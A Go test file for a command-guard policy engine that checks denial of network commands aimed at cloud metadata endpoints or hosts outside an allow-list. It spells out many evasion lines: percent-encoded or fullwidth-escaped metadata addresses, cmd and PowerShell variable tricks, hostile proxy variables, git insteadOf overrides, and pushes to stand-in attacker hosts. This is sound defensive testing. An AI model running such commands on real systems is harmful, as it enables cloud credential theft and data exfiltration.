package policy

import (
	"strings"
	"testing"
)

// Round 9 of lane F-GUARDBODY (NETRULE-2, NETRULE-3, SELFAPPR-BODY-4): an
// encoded dot in an IPv4 host (MUST-1), unreadable host text denied only
// where a client dials it (MUST-2), GIT_CONFIG_KEY_<n> read line-wide
// (MUST-3), git's per-verb valued short options (MUST-4), the curl
// expansion and glob byte bounds (MUST-5, SHOULD-1), the environment
// values read once per line (MUST-6) and the proxy variable spellings
// (SHOULD-2).

// r9md is the metadata address with its dots percent-encoded.
const r9md = "169%2e254%2e169%2e254"

// TestNetworkEncodedDot is MUST-1 through the engine: a host whose dots
// are percent-encoded is read decoded in every dialed position, and an
// IPv6 zone id is still not an escape.
func TestNetworkEncodedDot(t *testing.T) {
	t.Parallel()
	cases := []coreRuleCase{
		sh("curl", "curl 'http://"+r9md+"/latest/'", "R-174", DecisionDeny),
		sh("curl, upper-case escapes", "curl 'http://169%2E254%2E169%2E254/latest/'", "R-174", DecisionDeny),
		sh("curl, scheme-less", "curl '"+r9md+"/latest/'", "R-174", DecisionDeny),
		sh("curl, one dot encoded", "curl 'http://169.254.169%2e254/latest/'", "R-174", DecisionDeny),
		sh("wget", "wget -qO- 'http://"+r9md+"/latest/'", "R-174", DecisionDeny),
		sh("git clone", "git clone 'http://"+r9md+"/x.git'", "R-174", DecisionDeny),
		sh("proxy variable", "HTTPS_PROXY=http://"+r9md+":80 curl https://example.com/", "R-174", DecisionDeny),
		sh("curl -x", "curl -x http://"+r9md+":80 https://example.com/", "R-174", DecisionDeny),
		sh("git insteadOf", "git -c url.http://"+r9md+"/.insteadOf=https://github.com/ clone https://github.com/o/r", "R-174", DecisionDeny),
		{
			name: "iwr", kind: KindShellExec, dialect: DialectPowerShell,
			target: "iwr 'http://" + r9md + "/latest/'", wantRule: "R-174", wantEnforce: DecisionDeny,
		},

		sh("an IPv6 zone id", "ping -c1 fe80::1%eth0", "", 0),
		sh("a bracketed IPv6 zone id", "curl 'http://[fe80::1%25eth0]/x'", "", 0),
		sh("an encoded dot in a public name", "curl 'https://example%2ecom/x'", "", 0),
	}
	runCoreRuleCases(t, cases, "R-174")
}

// TestNetworkEncodedDotLists is MUST-1 against the configured lists:
// deny_hosts and R-175 read the decoded address.
func TestNetworkEncodedDotLists(t *testing.T) {
	t.Parallel()
	denyEng := netEngine(t, ModeEnforce, nil, []string{"10.9.9.9"})
	privEng := netEngine(t, ModeEnforce, nil, nil, Override{RuleID: "R-175", Decision: &netAsk, Source: "user"})
	cases := []struct {
		name, cmd string
		eng       *Engine
		rule      string
		hit       bool
	}{
		{"deny list: encoded dots", "curl http://10%2e9%2e9%2e9/x", denyEng, "R-174", true},
		{"deny list: another address", "curl http://10%2e9%2e9%2e8/x", denyEng, "R-174", false},
		{"private: encoded dots", "curl http://10%2e0%2e0%2e5/x", privEng, "R-175", true},
		{"private: a public name", "curl http://example%2ecom/x", privEng, "R-175", false},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			v := tc.eng.Evaluate(netEvent(tc.cmd))
			if got := v.RuleID == tc.rule; got != tc.hit {
				t.Fatalf("%q = %s/%s (%q), want %s hit %v", tc.cmd, v.RuleID, v.Decision, v.Reason, tc.rule, tc.hit)
			}
		})
	}
}

// TestNetworkUnreadableOnlyWhenDialed is MUST-2: text the guard cannot
// read as a host is denied only where a client dials it (a URL operand,
// --url, a proxy option or variable, an insteadOf base, an --expand-
// result); the every-argument scan skips it (a commit message, a body, a
// header, a -w format). A host that starts with a shell variable reference
// is not read (NETRULE-1); the literal host before a cmd `%NAME%`
// reference is (round 10, MUST-1); bad percent encoding that is not a
// reference is denied.
func TestNetworkUnreadableOnlyWhenDialed(t *testing.T) {
	t.Parallel()
	const md = "169.254.169.254"
	cmdCase := func(name, line string, rule string, d Decision) coreRuleCase {
		return coreRuleCase{name: name, kind: KindShellExec, dialect: DialectCmd, target: line, wantRule: rule, wantEnforce: d}
	}
	psCase := func(name, line string, rule string, d Decision) coreRuleCase {
		return coreRuleCase{name: name, kind: KindShellExec, dialect: DialectPowerShell, target: line, wantRule: rule, wantEnforce: d}
	}
	cases := []coreRuleCase{
		// Not dialed: allowed.
		sh("a commit message", `git commit -m "docs: use https://%s/ as the mirror template"`, "", 0),
		sh("a second -m", `git commit -m x -m 'Use https://%HOST%/api'`, "", 0),
		sh("a tag message", `git tag -a v1 -m 'mirror: https://%s/releases'`, "", 0),
		sh("a log grep", `git log --grep='https://%s'`, "", 0),
		sh("an ssh command", `ssh host "printf 'https://%s/'"`, "", 0),
		sh("a JSON body", `curl -X POST https://api.example.com/hooks -d '{"url":"https://%s.example.com/hook"}'`, "", 0),
		sh("a Python format in a body", `curl -X POST https://api.example.com/hooks -d '{"callback":"http://%(host)s/cb"}'`, "", 0),
		sh("a -w format", `curl -sS -o /dev/null -w 'https://%{remote_ip}/' https://example.com/`, "", 0),
		sh("--data-urlencode", `curl --data-urlencode 'u=https://%s/' https://api.example.com/x`, "", 0),
		sh("a Referer header", `curl -H 'Referer: https://%s/' https://example.com/`, "", 0),
		sh("wget --post-data", `wget --post-data 'u=https://%s/' https://example.com/`, "", 0),
		sh("an xh item", `xh POST https://example.com/x url=https://%s/`, "", 0),
		psCase("irm -Body", `irm -Method Post https://example.com/x -Body 'https://%s/'`, "", 0),
		cmdCase("a cmd curl -d body", `curl -d "u=https://%s/" https://example.com/x`, "", 0),

		// A dialed host that starts with a variable reference: not read
		// (NETRULE-1).
		sh("a POSIX variable host", `curl "http://$H/x"`, "", 0),
		sh("a braced POSIX variable host", `curl "http://${H}/x"`, "", 0),
		cmdCase("a cmd variable host", `curl http://%SERVER%/x`, "", 0),
		cmdCase("a cmd variable proxy", `curl -x http://%PROXY%:80 https://example.com/`, "", 0),
		psCase("a PowerShell env host", `iwr "http://$env:H/x"`, "", 0),

		// Bad percent encoding in a dialed position: denied.
		sh("a URL operand", `curl 'http://%zz/x'`, "R-174", DecisionDeny),
		sh("a printf verb as the host", `curl 'https://%s/'`, "R-174", DecisionDeny),
		sh("--url", `curl --url 'http://%zz/x'`, "R-174", DecisionDeny),
		sh("a proxy option", `curl -x 'http://%zz:80' https://example.com/`, "R-174", DecisionDeny),
		sh("a proxy variable", `HTTPS_PROXY=http://%zz:80 curl https://example.com/`, "R-174", DecisionDeny),
		sh("an insteadOf base", `git -c url.http://%zz/.insteadOf=https://github.com/ clone https://github.com/o/r`, "R-174", DecisionDeny),
		sh("an --expand-url result", `curl --variable h=%zz --expand-url 'http://{{h}}/'`, "R-174", DecisionDeny),

		// A cmd variable after a literal host (round 10, MUST-1): the text
		// before the reference is the host; with X set to `/` the client
		// dials it.
		psCase("PowerShell, cmd /c curl", `$env:X='/'; cmd /c "curl http://`+md+`%X%latest/meta-data/"`, "R-174", DecisionDeny),
		psCase("PowerShell, cmd /c curl -x", `$env:X='/'; cmd /c "curl -x http://`+md+`%X% https://example.com/"`, "R-174", DecisionDeny),
		psCase("PowerShell, cmd /c git clone", `$env:X='/'; cmd /c "git clone http://`+md+`%X%x"`, "R-174", DecisionDeny),
		sh("posix, cmd.exe /c curl", `X=/ cmd.exe /c "curl http://`+md+`%X%latest/meta-data/"`, "R-174", DecisionDeny),
		cmdCase("cmd, a set variable", `curl http://`+md+`%HOMEPATH%/latest/`, "R-174", DecisionDeny),
		cmdCase("cmd, a decimal host", `curl http://2852039166%X%/latest/`, "R-174", DecisionDeny),
		cmdCase("cmd, wget", `wget http://`+md+`%X%latest/`, "R-174", DecisionDeny),
		cmdCase("cmd, git clone", `git clone http://`+md+`%X%x`, "R-174", DecisionDeny),
		cmdCase("cmd, curl -x", `curl -x http://`+md+`%X% https://example.com/`, "R-174", DecisionDeny),
		cmdCase("cmd, an underscore name", `curl http://`+md+`%_X%latest/`, "R-174", DecisionDeny),
		cmdCase("cmd, PowerShell iwr", `powershell -c "iwr http://`+md+`%X%latest/"`, "R-174", DecisionDeny),
		// Still denied: an edit with a two-hex name, a bad escape.
		cmdCase("cmd, %CD:~0,0%", `curl http://`+md+`%CD:~0,0%/latest/`, "R-174", DecisionDeny),
		cmdCase("cmd, %41%", `curl http://%41%/latest/`, "R-174", DecisionDeny),

		// A reference in the port (round 11, MUST-1): the port is cut from
		// the literal host before it is read.
		cmdCase("cmd, a port reference", `curl http://`+md+`:%P%/latest/meta-data/`, "R-174", DecisionDeny),
		psCase("PowerShell, cmd /c, a port reference", `$env:P='80'; cmd /c "curl http://`+md+`:%P%/latest/"`, "R-174", DecisionDeny),
		cmdCase("cmd, curl -x, a port reference", `curl -x http://`+md+`:%P% https://example.com/`, "R-174", DecisionDeny),
		cmdCase("cmd, wget, a port reference", `wget http://`+md+`:%P%/latest/`, "R-174", DecisionDeny),
		cmdCase("cmd, git clone, a port reference", `git clone http://`+md+`:%P%/x`, "R-174", DecisionDeny),
		cmdCase("cmd, PowerShell iwr, a port reference", `powershell -c "iwr http://`+md+`:%P%/latest/"`, "R-174", DecisionDeny),
		cmdCase("cmd, set HTTPS_PROXY, a port reference", `set HTTPS_PROXY=http://`+md+`:%P% && curl https://example.com/`, "R-174", DecisionDeny),
		cmdCase("cmd, insteadOf, a port reference", `git -c url.http://`+md+`:%P%/.insteadOf=https://github.com/ clone https://github.com/o/r`, "R-174", DecisionDeny),
		cmdCase("cmd, a decimal host, a port reference", `curl http://2852039166:%P%/latest/`, "R-174", DecisionDeny),
		cmdCase("cmd, the GCE name, a port reference", `curl http://metadata.google.internal:%P%/computeMetadata/v1/`, "R-174", DecisionDeny),
		cmdCase("cmd, port digits then a reference", `curl http://`+md+`:8%P%/latest/`, "R-174", DecisionDeny),
		cmdCase("cmd, IPv6, a port reference", `curl http://[fd00:ec2::254]:%P%/latest/`, "R-174", DecisionDeny),
		// No deny row reads these: allowed.
		cmdCase("cmd, localhost, a port reference", `curl http://localhost:%PORT%/x`, "", 0),
		cmdCase("cmd, a host and a port reference", `curl http://%HOST%:%PORT%/x`, "", 0),
		cmdCase("cmd, a public host, a port reference", `curl http://example.com:%PORT%/x`, "", 0),

		// A `%` normalization makes (fullwidth U+FF05, small U+FE6A) is
		// no escape (round 10, found by FuzzURLReadings): unreadable where
		// dialed, skipped elsewhere.
		sh("a small percent sign", "curl 'http://\ufe6a/x'", "R-174", DecisionDeny),
		sh("fullwidth percent escapes", "curl 'http://\uff0531\uff0536\uff0539.254.169.254/x'", "R-174", DecisionDeny),
		sh("fullwidth encoded dots", "curl 'http://169\uff052e254\uff052e169\uff052e254/latest/'", "R-174", DecisionDeny),
		sh("an encoded small percent sign", "curl 'http://%EF%B9%AA/x'", "R-174", DecisionDeny),
		sh("a small percent sign in a commit message", "git commit -m 'see http://\ufe6as/'", "", 0),
	}
	runCoreRuleCases(t, cases, "R-174")

	eng := netEngine(t, ModeEnforce, nil, nil)
	v := eng.Evaluate(netEvent(`curl 'http://%zz/x'`))
	if !strings.Contains(v.Reason, "a host the guard cannot read") || strings.Contains(v.Reason, "metadata") {
		t.Errorf("unreadable host reason = %q, want one naming a host the guard cannot read and no metadata endpoint", v.Reason)
	}
	ev := netEvent(`curl http://` + md + `%X%latest/meta-data/`)
	ev.Dialect = DialectCmd
	if v := eng.Evaluate(ev); !strings.Contains(v.Reason, "metadata") {
		t.Errorf("host before a reference: reason = %q, want the metadata endpoint", v.Reason)
	}

	// The host before a reference is read against the other network rows
	// too (round 10, MUST-1), a port reference cut first (round 11,
	// MUST-1). An allow-list never counts a host holding a reference as
	// listed: what the variable holds is unknown (round 11, MUST-2).
	r176 := Override{RuleID: "R-176", Decision: &netAsk, Source: "user"}
	allow := netEngine(t, ModeEnforce, []string{"example.com", "github.com"}, nil, r176)
	empty := netEngine(t, ModeEnforce, nil, nil, r176)
	deny := netEngine(t, ModeEnforce, nil, []string{"10.9.9.9"})
	priv := netEngine(t, ModeEnforce, nil, nil, Override{RuleID: "R-175", Decision: &netAsk, Source: "user"})
	P, C, W := DialectPosix, DialectCmd, DialectPowerShell
	lists := []struct {
		name, line string
		dialect    Dialect
		eng        *Engine
		rule       string
		d          Decision
	}{
		{"deny_hosts", `curl http://10.9.9.9%X%x`, C, deny, "R-174", DecisionDeny},
		{"deny_hosts, a port reference", `curl http://10.9.9.9:%P%/x`, C, deny, "R-174", DecisionDeny},
		{"private address", `curl http://10.0.0.5%X%x`, C, priv, "R-175", DecisionAsk},
		{"private address, a port reference", `curl http://10.0.0.5:%P%/x`, C, priv, "R-175", DecisionAsk},
		{"allow-list", `curl https://evil.example%X%x`, C, allow, "R-176", DecisionAsk},
		{"allow-list, a listed host before a reference", `curl https://example.com%X%x`, C, allow, "R-176", DecisionAsk},
		{"allow-list, a listed prefix", `$env:X='.'; cmd /c "curl https://github.com%X%evil.org/x"`, W, allow, "R-176", DecisionAsk},
		{"allow-list, a variable host", `$env:H='evil.org'; cmd /c "curl https://%H%/x"`, W, allow, "R-176", DecisionAsk},
		{"allow-list, a cmd variable host", `curl https://%SERVER%/x`, C, allow, "R-176", DecisionAsk},
		{"allow-list, a variable proxy", `curl -x http://%PROXY%:80 https://github.com/`, C, allow, "R-176", DecisionAsk},
		{"allow-list, a listed host then a variable one", `curl https://github.com/ https://github.com%X%evil.org/`, C, allow, "R-176", DecisionAsk},
		{"allow-list, a reference inside a label", `curl https://web%NODE%.example.com/`, C, allow, "R-176", DecisionAsk},
		{"allow-list, a reference after a dash", `curl https://api-%ENV%.example.com/`, C, allow, "R-176", DecisionAsk},
		{"allow-list, a port reference", `curl https://github.com:%PORT%/x`, C, allow, "R-176", DecisionAsk},
		{"empty list, loopback before a reference", `curl http://localhost%X%evil.org/x`, C, empty, "R-176", DecisionAsk},
		{"allow-list, a POSIX variable host", `H=evil.org; curl "https://$H/x"`, P, allow, "R-176", DecisionAsk},
		{"allow-list, a POSIX variable label", `curl "https://$X.github.com/"`, P, allow, "R-176", DecisionAsk},
		{"allow-list, a braced POSIX variable label", `curl "https://${X}.github.com/"`, P, allow, "R-176", DecisionAsk},
		{"allow-list, a POSIX variable inside a label", `curl "https://web$NODE.example.com/"`, P, allow, "R-176", DecisionAsk},
		{"allow-list, a PowerShell env label", `iwr "https://$env:X.github.com/"`, W, allow, "R-176", DecisionAsk},
		{"allow-list, a listed host, a POSIX variable path", `curl "https://github.com/$X"`, P, allow, "", 0},
		{"allow-list, a listed host", `curl https://github.com/x`, C, allow, "", 0},
		{"allow-list, a reference in a commit message", `git commit -m x -m 'Use https://%HOST%/api'`, P, allow, "", 0},
		{"allow-list, a printf verb in a commit message", `git commit -m "docs: use https://%s/ as the mirror template"`, P, allow, "", 0},
	}
	for _, tc := range lists {
		ev := netEvent(tc.line)
		ev.Dialect = tc.dialect
		v := tc.eng.Evaluate(ev)
		if v.RuleID != tc.rule || (tc.rule != "" && v.Decision != tc.d) {
			t.Errorf("%s: %q = %s/%s (%q), want %s/%s", tc.name, tc.line, v.RuleID, v.Decision, v.Reason, tc.rule, tc.d)
		}
	}
	ev = netEvent(`curl https://%SERVER%/x`)
	ev.Dialect = DialectCmd
	if v := allow.Evaluate(ev); !strings.Contains(v.Reason, "%server%") || !strings.Contains(v.Reason, "shell variable") {
		t.Errorf("variable host under an allow-list: reason = %q, want the host and a shell variable named", v.Reason)
	}
}

// TestNetworkGitConfigEnv is MUST-3: a GIT_CONFIG_KEY_<n> the line
// exports, assigns or sets through PowerShell is read line-wide.
func TestNetworkGitConfigEnv(t *testing.T) {
	t.Parallel()
	const md = "169.254.169.254"
	cases := []coreRuleCase{
		sh("export, scp-like base", "export GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=url.git@"+md+":x.insteadOf GIT_CONFIG_VALUE_0=https://github.com/; git clone https://github.com/o/r", "R-174", DecisionDeny),
		sh("export, two-slash base", "export GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=url.http://"+md+"/.insteadOf GIT_CONFIG_VALUE_0=https://github.com/; git clone https://github.com/o/r", "R-174", DecisionDeny),
		sh("assigned, exported later", "GIT_CONFIG_COUNT=1; GIT_CONFIG_KEY_0=url.git@"+md+":x.insteadOf; GIT_CONFIG_VALUE_0=https://github.com/; export GIT_CONFIG_COUNT GIT_CONFIG_KEY_0 GIT_CONFIG_VALUE_0; git clone https://github.com/o/r", "R-174", DecisionDeny),
		sh("a later index", "export GIT_CONFIG_COUNT=2 GIT_CONFIG_KEY_1=url.http://"+md+"/.pushInsteadOf GIT_CONFIG_VALUE_1=https://github.com/; git push https://github.com/o/r main", "R-174", DecisionDeny),
		sh("the unit's own environment", "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=url.git@"+md+":x.insteadOf GIT_CONFIG_VALUE_0=https://github.com/ git clone https://github.com/o/r", "R-174", DecisionDeny),
		{
			name: "PowerShell $env:", kind: KindShellExec, dialect: DialectPowerShell,
			target:   "$env:GIT_CONFIG_COUNT=1; $env:GIT_CONFIG_KEY_0='url.git@" + md + ":x.insteadOf'; $env:GIT_CONFIG_VALUE_0='https://github.com/'; git clone https://github.com/o/r",
			wantRule: "R-174", wantEnforce: DecisionDeny,
		},

		sh("another key", "export GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.autocrlf GIT_CONFIG_VALUE_0=false; git clone https://github.com/o/r", "", 0),
		sh("a public base", "export GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=url.https://mirror.example.com/.insteadOf GIT_CONFIG_VALUE_0=https://github.com/; git clone https://github.com/o/r", "", 0),
		sh("not a git unit", "export GIT_CONFIG_KEY_0=url.http://"+md+"/.insteadOf; curl https://example.com/", "", 0),
	}
	runCoreRuleCases(t, cases, "R-174")
}

// TestNetworkProxyEnvSpellings is SHOULD-2: the setters R-171's loopback
// exemption reads set a proxy variable the HTTP clients after them read.
func TestNetworkProxyEnvSpellings(t *testing.T) {
	t.Parallel()
	const px = "http://169.254.169.254:80"
	ps := func(name, line string) coreRuleCase {
		return coreRuleCase{name: name, kind: KindShellExec, dialect: DialectPowerShell, target: line, wantRule: "R-174", wantEnforce: DecisionDeny}
	}
	cases := []coreRuleCase{
		ps("${env:NAME} =", "${env:https_proxy} = '"+px+"'; iwr https://example.com/"),
		ps("SetEnvironmentVariable", "[Environment]::SetEnvironmentVariable('HTTPS_PROXY', '"+px+"'); iwr https://example.com/"),
		ps("Set-Item Env:", "Set-Item Env:HTTPS_PROXY "+px+"; iwr https://example.com/"),
		ps("$env:NAME =", "$env:HTTPS_PROXY = '"+px+"'; curl.exe https://example.com/"),
		{
			name: "cmd set", kind: KindShellExec, dialect: DialectCmd,
			target: "set HTTPS_PROXY=" + px + " && curl https://example.com/", wantRule: "R-174", wantEnforce: DecisionDeny,
		},
		sh("csh setenv", "setenv HTTPS_PROXY "+px+"; curl https://example.com/", "R-174", DecisionDeny),
		sh("fish set -gx", "set -gx HTTPS_PROXY "+px+"; curl https://example.com/", "R-174", DecisionDeny),
		sh("declare -x", "declare -x all_proxy="+px+"; wget https://example.com/", "R-174", DecisionDeny),

		sh("a corporate proxy", "export HTTPS_PROXY=http://proxy.corp.example:3128; curl https://example.com/", "", 0),
		sh("a proxy from the environment", "export HTTPS_PROXY=$PROXY; curl https://example.com/", "", 0),
		ps("a PowerShell corporate proxy", "${env:https_proxy} = 'http://proxy.corp.example:3128'; iwr https://example.com/").clear(),
	}
	runCoreRuleCases(t, cases, "R-174")
}

// clear makes a row expect no hit.
func (c coreRuleCase) clear() coreRuleCase {
	c.wantRule, c.wantEnforce = "", 0
	return c
}

// TestNetworkEnvValuesOncePerLine is MUST-6: one proxy value read for
// many clients, and a family past maxLineEnvValues values is one host the
// guard cannot read.
func TestNetworkEnvValuesOncePerLine(t *testing.T) {
	t.Parallel()
	many := func(n int) string {
		var b strings.Builder
		for i := range n {
			b.WriteString("export HTTPS_PROXY=http://h")
			b.WriteString(strings.Repeat("x", i%7+1))
			b.WriteString(".example.org:")
			b.WriteString(strings.Repeat("1", i/7+1))
			b.WriteString("; curl https://example.org/; ")
		}
		return b.String()
	}
	cases := []coreRuleCase{
		sh("one proxy, many clients", "export HTTPS_PROXY=http://proxy:3128; "+strings.Repeat("curl https://example.org/x; ", 200), "", 0),
		sh("a few proxies", many(3), "", 0),
		sh("more proxy values than the reader takes", many(maxLineEnvValues+1), "R-174", DecisionDeny),
	}
	runCoreRuleCases(t, cases, "R-174")
}

// TestGitVerbValuedShortOptions is MUST-4: a git verb's valued short
// options (git 2.53 docs) consume their value, and the others do not, so
// `push -u` (--set-upstream), `fetch -u` (--update-head-ok) and
// `ls-remote -b` (--branches) leave the repository operand in place; push
// reads --repo when it has no repository operand.
func TestGitVerbValuedShortOptions(t *testing.T) {
	t.Parallel()
	allowEng := netEngine(t, ModeEnforce, []string{"github.com"}, nil, Override{RuleID: "R-176", Decision: &netAsk, Source: "user"})
	defEng := netEngine(t, ModeEnforce, nil, nil)
	denyEng := netEngine(t, ModeEnforce, nil, []string{"pastebin.com"})
	cases := []struct {
		name, cmd string
		eng       *Engine
		rule      string
		hit       bool
	}{
		{"push -u", "git push -u git@evil.example:o/r main", allowEng, "R-176", true},
		{"push -u, scp-like", "git push -u evil.example:o/r HEAD", allowEng, "R-176", true},
		{"fetch -u", "git fetch -u evil.example:o/r", allowEng, "R-176", true},
		{"ls-remote -b", "git ls-remote -b git@evil.example:o/r", allowEng, "R-176", true},
		{"push -o", "git push -o ci.skip evil.example:o/r", allowEng, "R-176", true},
		{"fetch -j", "git fetch -j 4 evil.example:o/r", allowEng, "R-176", true},
		{"fetch -o", "git fetch -o x evil.example:o/r", allowEng, "R-176", true},
		{"ls-remote -o", "git ls-remote -o x evil.example:o/r", allowEng, "R-176", true},
		{"clone -o", "git clone -o up git@evil.example:o/r", allowEng, "R-176", true},
		{"clone -b", "git clone -b main git@evil.example:o/r", allowEng, "R-176", true},
		{"clone -bmain", "git clone -bmain git@evil.example:o/r", allowEng, "R-176", true},
		{"push --repo=", "git push --repo=git@evil.example:o/r", allowEng, "R-176", true},
		{"push --repo", "git push --repo git@evil.example:o/r", allowEng, "R-176", true},
		{"push -u origin", "git push -u origin main", allowEng, "R-176", false},
		{"push -u, allowed host", "git push -u git@github.com:o/r main", allowEng, "R-176", false},
		{"clone -b, allowed host", "git clone -b main git@github.com:o/r", allowEng, "R-176", false},
		{"push --repo, allowed host", "git push --repo=https://github.com/o/r", allowEng, "R-176", false},
		{"push -o, a value that looks like a host", "git push -o evil.example:o/r origin", allowEng, "R-176", false},
		{"default: push -u", "git push -u 169.254.169.254:o/r main", defEng, "R-174", true},
		{"default: ls-remote -b", "git ls-remote -b 169.254.169.254:o/r", defEng, "R-174", true},
		{"deny list: push -u", "git push -u git@pastebin.com:o/r HEAD", denyEng, "R-174", true},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			v := tc.eng.Evaluate(netEvent(tc.cmd))
			if got := v.RuleID == tc.rule; got != tc.hit {
				t.Fatalf("%q = %s/%s (%q), want %s hit %v", tc.cmd, v.RuleID, v.Decision, v.Reason, tc.rule, tc.hit)
			}
		})
	}
}

// TestCurlExpandBudget is MUST-5: an expansion's size is worked out before
// it is built, past the budget it is not built, and a second reading of
// the same expansion draws nothing more.
func TestCurlExpandBudget(t *testing.T) {
	t.Parallel()
	big := strings.Repeat("a", 20<<10)
	bomb := "http://" + strings.Repeat("{{h}}", 5000) + "/"
	b := newVarBudget()
	if got, ok := curlExpand(bomb, map[string]string{"h": big}, b); ok || got != bomb {
		t.Errorf("curlExpand(5000 refs to 20 KB) = %d bytes, ok %v; want the value as written, ok false", len(got), ok)
	}
	if got, ok := curlExpand(bomb, map[string]string{"h": big}, nil); ok || got != bomb {
		t.Errorf("curlExpand(bomb, nil budget) = %d bytes, ok %v; want the value as written, ok false", len(got), ok)
	}
	b = newVarBudget()
	before := b.bytes
	vars := map[string]string{"h": "api.example.com", "p": "x"}
	for range 3 {
		got, ok := curlExpand("https://{{h}}/{{p:trim}}/{{q}}", vars, b)
		if !ok || got != "https://api.example.com/x/{{q}}" {
			t.Fatalf("curlExpand = %q, %v; want https://api.example.com/x/{{q}}", got, ok)
		}
	}
	if spent, want := before-b.bytes, len("api.example.com")-len("{{h}}")+len("x")-len("{{p:trim}}"); spent != want {
		t.Errorf("three readings drew %d bytes, want one reading's growth, %d", spent, want)
	}
	if got, ok := curlExpand("https://{{h}}/", nil, b); !ok || got != "https://{{h}}/" {
		t.Errorf("curlExpand with no variables = %q, %v", got, ok)
	}
}

// TestCurlGlobBytes is SHOULD-1: a glob's URL count times its length is
// bounded per glob and charged to the line, and an operand whose glob is
// past the bounds before its host ends is a host the guard cannot read.
func TestCurlGlobBytes(t *testing.T) {
	t.Parallel()
	lit := strings.Repeat("a", 1<<20)
	if urls, _, over, ok := curlGlob("https://example.com/" + lit + "[1-256]"); !over || !ok || urls != nil {
		t.Errorf("a 256-URL glob of a 1 MB literal: %d URLs, over %v, ok %v; want over", len(urls), over, ok)
	}
	b := newVarBudget()
	part := strings.Repeat("b", 120<<10)
	built := 0
	for i := range 16 {
		texts, over := globURLs(b, "https://example.com/"+string(rune('a'+i))+part+"[1-16]", spellCurl|spellGlob)
		if !over {
			built += len(texts) - 1
		}
	}
	if built == 0 || built >= 16*16 {
		t.Errorf("16 globs of 120 KB built %d URLs, want some and not all (the line's byte budget)", built)
	}
	for _, tc := range []struct {
		u    string
		want bool
	}{
		{"https://example.com/[1-300]", true},
		{"https://example.com?x=[1-300]", true},
		{"example.com/[1-300]", true},
		{`https:\\example.com\[1-300]`, true},
		{"https://h[1-300].example.com/", false},
		{"http://127.0.0.[1-300]:8820/x", false},
		{"https:/[1-300].example.com/", false},
		{"[1-300].example.com/", false},
		{"https://example.com/x", true},
	} {
		if got := globHostDecided(tc.u); got != tc.want {
			t.Errorf("globHostDecided(%q) = %v, want %v", tc.u, got, tc.want)
		}
	}
	cases := []coreRuleCase{
		sh("a host glob past the bound", "curl 'http://169.254.169.[254-254]/"+lit+"[1-256]'", "R-174", DecisionDeny),
		sh("a host glob past the count", "curl 'https://h[1-300].example.com/'", "R-174", DecisionDeny),
		sh("a path glob past the bound", "curl 'https://example.com/"+lit+"[1-256]'", "", 0),
		sh("a path glob past the count", "curl 'https://example.com/a[1-300].txt'", "", 0),
	}
	runCoreRuleCases(t, cases, "R-174")
}

// r9TerminateLines are round 9's lines for TestGuardTerminatesOnOrdinaryLines:
// 4000 repeats of a proxy export and a curl (MUST-6, 75 s before), a 20 KB
// curl variable referenced 5000 and 25000 times (MUST-5), a 256-URL glob
// of a 1 MB literal and 16 globs of 120 KB (SHOULD-1).
func r9TerminateLines() []string {
	var exports strings.Builder
	for i := range 4000 {
		exports.WriteString("export HTTPS_PROXY=http://h")
		exports.WriteString(strings.Repeat("x", i%13+1))
		exports.WriteString(".example.org:3128; curl https://example.org/")
		exports.WriteString(strings.Repeat("n", i%11+1))
		exports.WriteString("; ")
	}
	big := strings.Repeat("a", 20<<10)
	part := strings.Repeat("b", 120<<10)
	return []string{
		exports.String(),
		"curl --variable h=" + big + " --expand-url 'http://" + strings.Repeat("{{h}}", 5000) + "/'",
		"curl --variable h=" + big + " --expand-url 'http://" + strings.Repeat("{{h}}", 25000) + "/'",
		"curl -X POST 'https://example.com/" + strings.Repeat("a", 1<<20) + "[1-256]'",
		strings.Repeat("curl 'https://example.com/"+part+"[1-16]'; ", 16),
	}
}
